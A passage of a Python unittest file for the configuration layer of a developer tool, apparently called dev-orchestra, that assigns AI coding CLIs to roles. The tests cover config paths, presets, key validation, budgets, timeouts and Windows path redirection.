        os.environ["DEV_ORCHESTRA2_CONFIG"] = explicit
        self.assertEqual(config_mod.global_config_path(), explicit)

    def test_user_providers_live_in_the_config_directory(self):
        expected = os.path.join(config_mod.global_config_dir(), "providers")
        self.assertEqual(config_mod.user_providers_dir(), expected)
        # A config file named explicitly may sit in a project checkout; the
        # code beside it is not imported.
        os.environ["DEV_ORCHESTRA2_CONFIG"] = os.path.join(self.tmp, "elsewhere", "explicit.yaml")
        self.assertEqual(config_mod.user_providers_dir(), expected)

    def test_global_dir_is_platform_appropriate(self):
        os.environ.pop("DEV_ORCHESTRA2_HOME")
        directory = config_mod.global_config_dir()
        self.assertTrue(directory.endswith(config_mod.APP_DIR_NAME))
        self.assertTrue(os.path.isabs(directory))

    def test_round_trip_through_disk(self):
        path = config_mod.global_config_path()
        data = config_mod.default_config()
        config_mod.write_config_file(path, data)
        self.assertEqual(config_mod.read_config_file(path), data)


UNITS_JUDGE_YAML = "units_judge:\n  provider: claude\n  model:\n    family: haiku\n    version: latest\n"


class TestUnitsJudgeConfig(IsolatedCase):
    """Moved from test_units_judge_config.py, which left with 1.x (#461)."""

    ROLE: ClassVar[Dict[str, Any]] = {"provider": "claude", "model": {"family": "haiku", "version": "latest"}}

    def problems(self, role: Any) -> list:
        data = config_mod.default_config()
        data["units_judge"] = role
        return config_mod.validate(data)

    def test_valid_block_validates(self):
        self.assertEqual(self.problems(self.ROLE), [])
        self.write(".dev-orchestra.yaml", "version: 1\n" + UNITS_JUDGE_YAML)
        loaded = config_mod.load(self.project)
        self.assertEqual((loaded.units_judge_spec() or {}).get("provider"), "claude")
        layer = {
            "units_judge": dict(self.ROLE, options={"effort": "low"}),
            "run": {"timeout_seconds": {"units_judge": 60}},
            "budgets": {"units_judge": 2},
        }
        self.assertEqual(config_validation.unknown_keys(layer), [])
        self.assertIn("units_judge", config_mod.READ_ONLY_BLOCKS)
        self.assertIn("units_judge", [seat.label for seat in config_mod.read_only_seats(loaded.data)])

    def test_bad_provider_refused(self):
        problems = self.problems({"provider": "no-such-cli", "model": self.ROLE["model"]})
        unknown = "units_judge: unknown provider 'no-such-cli'"
        self.assertTrue(any(p.startswith(unknown) for p in problems), problems)
        self.assertIn("units_judge: provider is required", self.problems({"model": self.ROLE["model"]}))
        self.assertEqual(self.problems("claude"), ["units_judge: must be a mapping with provider and model"])

    def test_units_judge_rejects_model_tiers_and_mode(self):
        tiered = dict(self.ROLE, model_tiers={"light": {"model": {"family": "sonnet", "version": "latest"}}})
        self.assertEqual(
            self.problems(tiered), ["units_judge.model_tiers: not supported; the judge runs one model"]
        )
        self.assertEqual(
            self.problems(dict(self.ROLE, mode="record")),
            ["units_judge.mode: not supported; the role block alone turns the judge on"],
        )

    def test_unused_budget_hidden(self):
        self.assertIn("units_judge", ledger_mod.BUDGETED_STAGES)
        book = ledger_mod.Ledger(self.cli_workspace(), dict(ledger_mod.DEFAULT_BUDGETS))
        self.assertNotIn("units_judge", book.summary()["budgets"])
        book.consume("units_judge")
        self.assertEqual(book.summary()["budgets"]["units_judge"], {"used": 1, "limit": 4, "remaining": 3})

    def test_units_judge_defaults_budget4_timeout300(self):
        self.assertEqual(ledger_mod.DEFAULT_BUDGETS["units_judge"], 4)
        loaded = config_mod.load(self.project)
        self.assertEqual(config_mod.run_timeout(loaded, "units_judge"), (300, "default"))
        self.assertEqual(config_mod.UNITS_JUDGE_TIMEOUT, 300)
        # The default configuration's deadlines stay the run roles' alone.
        self.assertNotIn("units_judge", config_mod.default_config()["run"]["timeout_seconds"])
        self.write(
            ".dev-orchestra.yaml",
            "version: 1\n" + UNITS_JUDGE_YAML + "run:\n  timeout_seconds:\n    units_judge: 90\n",
        )
        loaded = config_mod.load(self.project)
        self.assertEqual(config_mod.run_timeout(loaded, "units_judge"), (90, "project"))
        data = config_mod.default_config()
        data["run"]["timeout_seconds"]["units_judge"] = 0
        refused = ["run.timeout_seconds.units_judge: must be a positive integer"]
        self.assertEqual(config_mod.validate(data), refused)

    def test_a_provider_only_the_judge_uses_is_referenced(self):
        data = {"units_judge": {"provider": "judge-cli", "model": {"family": "small"}}}
        self.assertEqual(config_mod.referenced_providers(data), ["judge-cli"])


class TestTheWizardsBase(IsolatedCase):
    """Moved from test_wizard.py, which left with 1.x (#461)."""

    def test_the_global_base_reads_the_preset_name_as_load_does(self):
        """No name, or `null`, means `standard`; an unknown one -- `""`
        included -- fits nothing, and the wizard's base must not read it as
        `standard`."""
        self.addCleanup(setattr, presets_mod, "installed_providers", presets_mod.installed_providers)
        setattr(presets_mod, "installed_providers", lambda: ["codex"])
        self.addCleanup(setattr, config_layers, "global_file", config_layers.global_file)
        default = config_mod.default_config()["implementer"]["provider"]
        standard = presets_mod.expand("standard", ["codex"]).values["implementer"]["provider"]
        self.assertNotEqual(default, standard)
        for layer, expected in (
            ({"version": 1}, standard),
            ({"version": 1, "preset": None}, standard),
            ({"version": 1, "preset": "standard"}, standard),
            ({"version": 1, "preset": ""}, default),
            ({"version": 1, "preset": "nope"}, default),
        ):
            with self.subTest(layer=layer):
                setattr(config_layers, "global_file", lambda layer=layer: layer)
                base = config_layers.fitted_base("global")
                self.assertEqual(base, config_mod.compose({"preset": layer.get("preset")}, {}, ["codex"])[0])
                self.assertEqual(base["implementer"]["provider"], expected)


class TestWithin(unittest.TestCase):
    """Moved from test_project_store.py, which left with 1.x (#461)."""

    def test_a_sibling_with_a_longer_name_is_outside(self):
        base = os.path.join(os.sep, "r", "repo")
        self.assertFalse(config_trust.within(base, os.path.join(os.sep, "r", "repo-evil")))
        self.assertTrue(config_trust.within(base, os.path.join(base, "x")))
        self.assertTrue(config_trust.within(base, base))

    def test_another_drive_is_outside(self):
        with mock.patch.object(os.path, "commonpath", side_effect=ValueError("drives")):
            self.assertFalse(config_trust.within("C:\\r", "D:\\r"))


class TestTheConfigModulesHoldTheirNames(unittest.TestCase):
    """``config`` re-exports what its helper modules define, and each name has one home.

    From test_skill.py's test_moved_names_live_in_their_new_home, which left
    with 1.x (#461): the configuration part of it, called on the modules.
    """

    def test_the_seat_walk_lives_in_config_seats(self):
        for name, value in (
            ("merge_tier", config_seats.merge_tier),
            ("SeatRun", config_seats.SeatRun),
            ("role_seats", config_seats.role_seats),
            ("reviewer_seats", config_seats.reviewer_seats),
            ("read_only_seats", config_seats.read_only_seats),
        ):
            self.assertEqual(value.__module__, "orchestra.config_seats", name)
            self.assertIs(getattr(config_mod, name), value, name)
        self.assertEqual(config_mod.WRITE_ROLES, ("implementer", "review_fixer"))

    def test_the_reviewer_helpers_live_in_config_reviewers(self):
        family = config_reviewers.default_reviewer_family
        self.assertEqual(family.__module__, "orchestra.config_reviewers")
        self.assertIs(config_mod.default_reviewer_family, family)
        self.assertIs(config_mod.make_reviewer, config_reviewers.make_reviewer)
        self.assertFalse(hasattr(policy_mod, "default_reviewer_family"))

    def test_dotted_paths_live_in_config_keys(self):
        data: Dict[str, Any] = {}
        config_keys.set_path(data, "review.code.max_iterations", 3)
        self.assertEqual(data, {"review": {"code": {"max_iterations": 3}}})
        self.assertEqual(config_keys.get_path(data, "review.code.max_iterations"), 3)
        config_keys.pop_path(data, "review.code.max_iterations")
        self.assertEqual(data, {})
        self.assertEqual(config_keys.split_path("reviewers[0].role"), ["reviewers", 0, "role"])
        self.assertEqual(
            config_keys.current_name("review.max_review_iterations"), "review.code.max_iterations"
        )
        for name, value in (
            ("set_path", config_keys.set_path),
            ("get_path", config_keys.get_path),
            ("coerce_scalar", config_keys.coerce_scalar),
        ):
            self.assertEqual(value.__module__, "orchestra.config_keys", name)
            self.assertIs(getattr(config_mod, name), value, name)


class TestStoredElsewhere(IsolatedCase):
    """Where a Microsoft Store Python really keeps a file (#235)."""

    def windows(self):
        patcher = mock.patch.object(config_paths, "on_windows", return_value=True)
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_nothing_redirected_is_none(self):
        self.windows()
        with mock.patch.object(config_paths, "real_location", lambda path: path):
            self.assertIsNone(config_paths.stored_elsewhere(config_mod.global_config_path()))
            self.assertEqual(config_mod.shown_location(self.tmp), self.tmp)

    def test_redirected_file_reports_where_it_really_is(self):
        real = self.redirect_config_home()
        path = config_mod.global_config_path()
        expected = os.path.join(real, "config.yaml")
        self.assertEqual(config_paths.stored_elsewhere(path), expected)
        self.assertEqual(config_mod.shown_location(path), "%s (stored at %s)" % (path, expected))
        self.assertEqual(config_paths.stored_elsewhere(config_mod.global_config_dir()), real)
        # The profile and AppData itself are where they seem to be.
        self.assertIsNone(config_paths.stored_elsewhere(os.environ["APPDATA"]))

    def test_user_adapter_hint_names_the_real_folder(self):
        real = self.redirect_config_home()
        expected = "user adapters load from %s (stored at %s)" % (
            config_mod.user_providers_dir(),
            os.path.join(real, "providers"),
        )
        self.assertTrue(config_mod.user_providers_hint().startswith(expected))

    def test_a_redirected_anchor_is_caught_by_the_packages_folder(self):
        """DEV_ORCHESTRA2_HOME outside the profile, under a folder that is
        itself redirected: the anchor moves with the file, so only the
        Packages signal sees it."""
        self.windows()
        self.set_env("HOME", os.path.join(self.tmp, "profile"))
        self.set_env("USERPROFILE", os.path.join(self.tmp, "profile"))
        local = os.path.join(self.tmp, "elsewhere", "AppData", "Local")
        home = os.path.join(local, "dev-orchestra")
        os.environ["DEV_ORCHESTRA2_HOME"] = home
        packages = os.path.join(local, "Packages", "X", "LocalCache", "Local")

        def fake(path):
            if path.startswith(local) and not path.startswith(os.path.join(local, "Packages")):
                return packages + path[len(local) :]
            return path

        with mock.patch.object(config_paths, "real_location", fake):
            path = config_mod.global_config_path()
            self.assertEqual(config_paths.stored_elsewhere(path), fake(path))

    def test_explicit_config_outside_the_profile(self):
        self.windows()
        self.set_env("HOME", os.path.join(self.tmp, "profile"))
        self.set_env("USERPROFILE", os.path.join(self.tmp, "profile"))
        explicit = os.path.join(self.tmp, "outside", "explicit.yaml")
        os.environ["DEV_ORCHESTRA2_CONFIG"] = explicit
        with mock.patch.object(config_paths, "real_location", lambda path: path):
            self.assertIsNone(config_paths.stored_elsewhere(config_mod.global_config_path()))
        moved = os.path.join(self.tmp, "moved", "explicit.yaml")
        with mock.patch.object(config_paths, "real_location", lambda p: moved if p == explicit else p):
            self.assertEqual(config_paths.stored_elsewhere(explicit), moved)

    def test_another_drive_falls_back_to_the_files_folder(self):
        self.windows()
        path = os.path.join(self.tmp, "other-drive", "config.yaml")
        moved = os.path.join(self.tmp, "moved", "config.yaml")
        with mock.patch("os.path.relpath", side_effect=ValueError("path is on mount 'D:'")):
            with mock.patch.object(config_paths, "real_location", lambda p: p):
                self.assertIsNone(config_paths.stored_elsewhere(path))
            with mock.patch.object(config_paths, "real_location", lambda p: moved if p == path else p):
                self.assertEqual(config_paths.stored_elsewhere(path), moved)

    def test_off_windows_nothing_is_reported_even_through_a_link(self):
        target = os.path.join(self.tmp, "target")
        os.makedirs(target)
        link = os.path.join(self.config_home, "linked")
        try:
            make_dir_link(link, target)
        except (OSError, subprocess.CalledProcessError, NotImplementedError) as exc:
            self.skipTest("cannot make a link here: %s" % exc)
        # tearDown, which runs first, may already have removed it with the tree.
        self.addCleanup(lambda: os.path.lexists(link) and remove_link(link))
        with mock.patch.object(config_paths, "on_windows", return_value=False):
            self.assertIsNone(config_paths.stored_elsewhere(os.path.join(link, "config.yaml")))
            self.assertEqual(config_mod.shown_location(link), link)


class TestStoredElsewhereOnDisk(IsolatedCase):
    """The real ``realpath``, only the platform forced: temp folders come with
    their own renames (``/var`` -> ``/private/var`` on macOS, 8.3 short names
    on Windows runners), which must not read as "stored elsewhere"."""

    def setUp(self):
        super().setUp()
        patcher = mock.patch.object(config_paths, "on_windows", return_value=True)
        patcher.start()
        self.addCleanup(patcher.stop)
        # The temp folder is the profile, so the anchor is the same on every runner.
        self.set_env("HOME", self.tmp)
        self.set_env("USERPROFILE", self.tmp)
        packages = "\\appdata\\local\\packages\\"
        real = os.path.realpath(self.tmp).lower().replace("/", "\\")
        if packages in real and packages not in self.tmp.lower().replace("/", "\\"):
            self.skipTest("this Python's temp folder is itself redirected into its package")

    def link(self, link, target):
        try:
            make_dir_link(link, target)
        except (OSError, subprocess.CalledProcessError, NotImplementedError) as exc:
            self.skipTest("cannot make a link here: %s" % exc)
        # tearDown, which runs first, may already have removed it with the tree.
        self.addCleanup(lambda: os.path.lexists(link) and remove_link(link))

    def test_a_plain_temp_folder_is_not_reported(self):
        path = config_mod.global_config_path()
        config_mod.write_config_file(path, config_mod.default_config())
        self.assertIsNone(config_paths.stored_elsewhere(path))
        self.assertIsNone(config_paths.stored_elsewhere(config_mod.global_config_dir()))
        self.assertEqual(config_mod.shown_location(path), path)

    def test_a_linked_folder_above_the_profile_is_not_reported(self):
        target = os.path.join(self.tmp, "target")
        os.makedirs(os.path.join(target, "profile", "dev-orchestra"))
        link = os.path.join(self.tmp, "linked")
        self.link(link, target)
        self.set_env("HOME", os.path.join(link, "profile"))
        self.set_env("USERPROFILE", os.path.join(link, "profile"))
        os.environ["DEV_ORCHESTRA2_HOME"] = os.path.join(link, "profile", "dev-orchestra")
        path = config_mod.global_config_path()
        config_mod.write_config_file(path, config_mod.default_config())
        self.assertIsNone(config_paths.stored_elsewhere(path))

    @unittest.skipUnless(sys.platform.startswith("win"), "8.3 short names are a Windows thing")
    def test_a_profile_spelled_by_its_short_name_is_not_reported(self):
        # Windows only: ctypes.windll exists nowhere else.
        import ctypes

        def spelled(function, path):
            size = function(path, None, 0)
            if not size:
                self.skipTest("cannot spell %s another way here" % path)
            buffer = ctypes.create_unicode_buffer(size)
            function(path, buffer, size)
            return buffer.value

        kernel32 = ctypes.windll.kernel32
        short = spelled(kernel32.GetShortPathNameW, self.tmp)
        long = spelled(kernel32.GetLongPathNameW, self.tmp)
        if short.lower() == long.lower():
            self.skipTest("no 8.3 short name for %s" % self.tmp)
        self.set_env("HOME", short)
        self.set_env("USERPROFILE", short)
        for base in (short, long):
            with self.subTest(base):
                os.environ["DEV_ORCHESTRA2_HOME"] = os.path.join(base, "cfg")
                path = config_mod.global_config_path()
                config_mod.write_config_file(path, config_mod.default_config())
                self.assertIsNone(config_paths.stored_elsewhere(path))
                self.assertIsNone(config_paths.stored_elsewhere(config_mod.global_config_dir()))

    def test_a_link_inside_the_config_folder_is_reported(self):
        target = os.path.join(self.tmp, "target")
        os.makedirs(target)
        link = os.path.join(self.config_home, "providers")
        self.link(link, target)
        reported = present(config_paths.stored_elsewhere(os.path.join(link, "x.py")))
        expected = os.path.join(os.path.realpath(target), "x.py")
        self.assertEqual(os.path.normcase(reported), os.path.normcase(expected))


class TestPresetLayering(IsolatedCase):
    """The global file's preset sits between the defaults and the files, and
    reaches only the roles and the panel no file sets."""

    def write_global(self, data):
        config_mod.write_config_file(config_mod.global_config_path(), data, "global")

    def ids(self, loaded):
        return [reviewer["id"] for reviewer in loaded.reviewers()]

    def test_the_global_preset_is_expanded(self):
        self.fake_clis(claude=True, codex=True)
        self.write_global({"version": 1, "preset": "quality"})
        loaded = config_mod.load(self.project)
        self.assertEqual((loaded.preset, loaded.preset_source), ("quality", "global"))
        self.assertEqual(
            loaded.role("implementer")["model"], {"family": "opus", "version": "latest", "effort": "high"}
        )
        self.assertEqual(
            self.ids(loaded),
            [
                "claude-general",
                "codex-general",
                "claude-security",
                "codex-security",
                "claude-architecture",
                "claude-test",
            ],
        )
        self.assertEqual(loaded.optimization_settings()["level"], "quality")
        self.assertIs(loaded.design_review_settings()["enabled"], True)
        self.assertEqual(loaded.design_panel_source, "fit")

    def test_design_skip_names_where_false_was_written(self):
        """The key, the origin and the file; a null or a value above it sets nothing or wins."""
        off, on, null, auto = (
            {"review": {"design": {"enabled": value}}} for value in (False, True, None, "auto")
        )
        key = "review.design.enabled"
        project = {"key": key, "from": "project", "file": ".dev-orchestra.yaml"}
        global_ = {"key": key, "from": "global", "file": "config.yaml"}
        preset = {"key": key, "from": "preset fast", "file": None}
        path = os.path.join(self.project, ".dev-orchestra.yaml")
        for name, settings, own, expected in (
            ("the default", {}, {}, None),
            ("quality", {"preset": "quality"}, {}, None),
            ("fast", {"preset": "fast"}, {}, preset),
            ("fast, on in the project", {"preset": "fast"}, on, None),
            ("fast, auto in the project", {"preset": "fast"}, auto, None),
            ("fast, null in the project", {"preset": "fast"}, null, preset),
            ("the global file", off, {}, global_),
            ("null over the global file", off, null, global_),
            ("the project's file", on, off, project),
        ):
            with self.subTest(name):
                self.write_global({"version": 1, **settings})
                config_mod.write_config_file(path, {"version": 1, **own}, "project")
                self.assertEqual(config_mod.load(self.project).design_skip(), expected)

    def test_a_global_override_survives_the_expansion(self):
        self.fake_clis(claude=True, codex=True)
        self.write_global({"version": 1, "preset": "fast", "review": {"parallel": False}})
        loaded = config_mod.load(self.project)
        self.assertIs(loaded.review_settings()["parallel"], False)
        self.assertEqual(loaded.optimization_settings()["level"], "aggressive")

    def test_a_listed_panel_replaces_the_fit_and_its_notes(self):
        self.fake_clis(claude=True)
        panel = [config_mod.make_reviewer("mine", "mock", "small")]
        self.write_global({"version": 1, "preset": "standard", "reviewers": panel})
        loaded = config_mod.load(self.project)
        self.assertEqual(self.ids(loaded), ["mine"])
        self.assertFalse(any("reviewer seat" in note for note in loaded.preset_notes), loaded.preset_notes)

    def test_an_unknown_preset_is_a_problem_and_expands_nothing(self):
        self.fake_clis(claude=True)
        self.write_global({"version": 1, "preset": "bogus"})
        loaded = config_mod.load(self.project, validate_result=False)
        self.assertEqual((loaded.preset, loaded.preset_source), (None, "invalid"))
        self.assertEqual(self.ids(loaded), [r["id"] for r in config_mod.default_config()["reviewers"]])
        self.assertIn(
            "preset: unknown 'bogus' (known: fast, quality, standard)", config_mod.validate(loaded.data)
        )
        with self.assertRaises(config_mod.ConfigError):
            config_mod.load(self.project)

    def test_a_project_file_cannot_name_a_preset(self):
        self.fake_clis(claude=True, codex=True)
        self.write_global({"version": 1, "preset": "fast"})
        self.write(".dev-orchestra.yaml", "version: 1\npreset: quality\n")
        with self.assertRaises(config_mod.ConfigError) as caught:
            config_mod.load(self.project)
        self.assertIn("preset: only the global file can name a preset for now", str(caught.exception))
        loaded = config_mod.load(self.project, validate_result=False)
        self.assertEqual(loaded.preset, "fast")
        self.assertEqual(loaded.optimization_settings()["level"], "aggressive")

    def test_standard_is_implicit_with_no_file(self):
        self.fake_clis(claude=True)
        loaded = config_mod.load(self.project)
        self.assertTrue(loaded.used_defaults)
        self.assertEqual((loaded.preset, loaded.preset_source), ("standard", "implicit"))
        self.assertEqual(self.ids(loaded), CLAUDE_FIT)

    def test_standard_is_implicit_in_a_file_that_names_none(self):
        self.fake_clis(claude=True)
        for layer in ({"version": 1}, {"version": 1, "review": {"parallel": False}}):
            with self.subTest(layer=layer):
                self.write_global(layer)
                loaded = config_mod.load(self.project)
                self.assertFalse(loaded.used_defaults)
                self.assertEqual((loaded.preset, loaded.preset_source), ("standard", "implicit"))
                self.assertEqual(self.ids(loaded), CLAUDE_FIT)

    def test_a_role_a_file_sets_is_not_fitted(self):
        self.fake_clis(codex=True)
        for role_layer in (
            {"model": {"family": "sonnet"}},
            {"options": {"permission_mode": "acceptEdits"}},
        ):
            with self.subTest(implementer=role_layer):
                self.write_global({"version": 1, "implementer": role_layer})
                loaded = config_mod.load(self.project, validate_result=False)
                implementer = loaded.role("implementer")
                self.assertEqual(implementer["provider"], "claude")
                family = role_layer.get("model", {}).get("family", "opus")
                self.assertEqual(implementer["model"]["family"], family)
                self.assertEqual(loaded.role("orchestrator")["provider"], "codex")
                notes = loaded.preset_notes
                self.assertIn("implementer is set by the global file and was not fitted", notes)
                self.assertFalse(any("implementer went to" in note for note in notes))

    def test_a_codex_role_a_file_sets_takes_no_preset_effort(self):
        self.fake_clis(codex=True)
        role = {"provider": "codex", "model": {"family": "recommended-coding"}}
        for name in presets_mod.NAMES:
            with self.subTest(preset=name):
                self.write_global({"version": 1, "preset": name, "implementer": role})
                loaded = config_mod.load(self.project)
                self.assertNotIn("effort", loaded.role("implementer")["model"])
                self.assertIn("effort", loaded.role("architect")["model"])


class TestWhatValidateUsedToMiss(IsolatedCase):
    """``workspace.dir`` of the wrong type, and keys nothing reads (#281)."""

    def test_workspace_dir_must_be_a_non_empty_string(self):
        for value in (".ai", "work/.ai", os.path.join(self.tmp, "abs"), None):
            data = config_mod.default_config()
            data["workspace"]["dir"] = value
            self.assertEqual(config_mod.validate(data), [], value)
        for value in (5, "", "  ", ["a"], True):
            data = config_mod.default_config()
            data["workspace"]["dir"] = value
            self.assertEqual(
                config_mod.validate(data),
                ["workspace.dir: must be a non-empty string or null (got %r)" % (value,)],
            )

    def test_a_refused_workspace_dir_reads_as_the_default(self):
        """`status` used to crash in os.path.isabs on `dir: 5`."""
        for value, expected in ((5, ".ai"), ("", ".ai"), (None, ".ai"), ("work", "work")):
            loaded = config_mod.LoadedConfig({"workspace": {"dir": value}}, None, None, True)
            self.assertEqual(loaded.workspace_dir(self.project), os.path.join(self.project, expected))
        self.assertEqual(config_mod.workspace_dir_of({"workspace": "broken"}), ".ai")

    def test_unknown_keys_are_found_with_the_key_they_resemble(self):
        layer = {
            "version": 1,
            "reveiw": {"max_review_iterations": 3},
            "review": {"timout_seconds": 60, "context": {"max_char": 5}, "design": {"enabeld": True}},
            "implementer": {"provder": "claude", "model": {"famly": "opus"}},
            "reviewers_extra": [{"id": "x", "provider": "mock", "relevence": "test"}],
            "workspace": {"zzz": 1},
        }
        self.assertEqual(
            config_mod.unknown_keys(layer),
            [
                ("reveiw", "review"),
                ("review.timout_seconds", "review.timeout_seconds"),
                ("review.context.max_char", "review.context.max_chars"),
                ("review.design.enabeld", "review.design.enabled"),
                ("implementer.provder", "implementer.provider"),
                ("implementer.model.famly", "implementer.model.family"),
                ("reviewers_extra[0].relevence", "reviewers_extra[0].relevance"),
                ("workspace.zzz", None),
            ],
        )

    def test_keys_that_are_the_users_own_are_not_unknown(self):
        """Provider options belong to the adapter, user adapters' included; tier
        names and run timeouts are checked by validate, or free."""
        layer = {
            "version": 1,
            "preset": "fast",
            "implementer": {
                "provider": "mycli",
                "model": {"family": "big", "version": "pinned", "id": "big-1"},
                "options": {"my_knob": 1, "args": ["--x"]},
                "model_tiers": {"light": {"provider": "mock", "options": {"anything": True}}},
            },
            "budgets": {"session_idle_reset_seconds": 60},
            "run": {"timeout_seconds": {"implementer": 60}},
            "reviewers": [
                {
                    "id": "a",
                    "provider": "mycli",
                    "model": {"family": "x"},
                    "options": {"temperature": 0},
                    "role": "security",
                    "high_risk_model": {"family": "y"},
                    "when": {"paths": ["src/**"]},
                    "relevance": "security",
                }
            ],
            "review": {
                "design": {"reviewers": [], "reviewers_extra": []},
                "context": {"surrounding": "none"},
            },
            "design": {"resume": {"max_age_seconds": 1}},
            "optimization": {"extra_security_paths": []},
            "language": {"reply": "ja", "rewrite": True},
        }
        self.assertEqual(config_mod.unknown_keys(layer), [])
        self.assertEqual(config_mod.unknown_keys(config_mod.default_config()), [])

    def test_an_unknown_key_in_high_risk_model_is_found(self):
        """`high_risk_model` is a model block: a misspelt family would otherwise be ignored."""
        seat = {"id": "a", "provider": "claude", "high_risk_model": {"famly": "opus", "provider": "codex"}}
        layer = {"reviewers": [seat], "review": {"design": {"reviewers": [dict(seat)]}}}
        self.assertEqual(
            config_mod.unknown_keys(layer),
            [
                ("reviewers[0].high_risk_model.famly", "reviewers[0].high_risk_model.family"),
                (
                    "review.design.reviewers[0].high_risk_model.famly",
                    "review.design.reviewers[0].high_risk_model.family",
                ),
            ],
        )
        # The provider in it is validate's to refuse, so it is not also an unknown key.
        problems = config_mod.validate(dict(config_mod.default_config(), reviewers=[seat]))
        self.assertTrue(any("high_risk_model.provider: not allowed" in p for p in problems), problems)
        project = {
            "reviewers_extra": [{"id": "x", "provider": "claude", "high_risk_model": {"famly": "opus"}}]
        }
        self.assertIn(
            "reviewers_extra[0].high_risk_model.famly in the project file: unknown key, ignored "
            "(did you mean reviewers_extra[0].high_risk_model.family?)",
            config_mod.unknown_key_warnings({}, project),
        )

    def test_effort_is_a_level_the_provider_takes(self):
        """In a role, a reviewer and its ``high_risk_model``, read off the adapter with no CLI started."""
        known = "(known: low, medium, high, xhigh, max)"
        with mock.patch.object(Provider, "_capture", side_effect=AssertionError("a CLI was started")):
            for provider, effort, said in (
                ("codex", "low", None),
                ("claude", "max", None),
                ("claude", None, None),
                ("agy", None, None),
                ("codex", "ultra", "model.effort 'ultra' is not a level the codex provider takes " + known),
                ("claude", 3, "model.effort 3 is not a level the claude provider takes " + known),
                ("claude", ["low"], "model.effort ['low'] is not a level the claude provider takes " + known),
                ("agy", "low", "model.effort 'low' cannot be set: the agy provider takes none"),
                ("nope", 3, "model.effort must be a string (got 3)"),
            ):
                model = {"family": "default", "effort": effort}
                seat = {"id": "a", "provider": provider, "model": model, "high_risk_model": model}
                data = dict(
                    config_mod.default_config(),
                    architect={"provider": provider, "model": model},
                    reviewers=[seat],
                )
                with self.subTest(provider=provider, effort=effort):
                    self.assertEqual(config_mod.unknown_keys(data), [])
                    found = [p for p in config_mod.validate(data) if "effort" in p]
                    if said is None:
                        self.assertEqual(found, [])
                        continue
                    self.assertEqual(len(found), 3, found)
                    self.assertEqual(found[0], "architect: " + said)
                    self.assertTrue(found[1].endswith(": " + said), found)
                    self.assertTrue(found[2].endswith(": high_risk_" + said), found)

    def test_a_block_that_cannot_be_read_names_the_key(self):
        """An alias or a tab in the indentation: an error naming the key, not a traceback."""
        for value in ("- *.sql\n", "a:\n\tb: 1\n"):
            with (
                self.subTest(value=value),
                self.assertRaisesRegex(config_mod.ConfigError, r"^review\.exclude: "),
            ):
                config_mod.coerce_scalar(value, "review.exclude")
        with self.assertRaisesRegex(config_mod.ConfigError, r"^review\.exclude: "):
            config_mod.coerce_scalar("- *.sql\n", "review.exclude")
        # On one line it is still the text it was typed as.
        self.assertEqual(config_mod.coerce_scalar("*.sql", "review.exclude"), "*.sql")


if __name__ == "__main__":
    unittest.main()
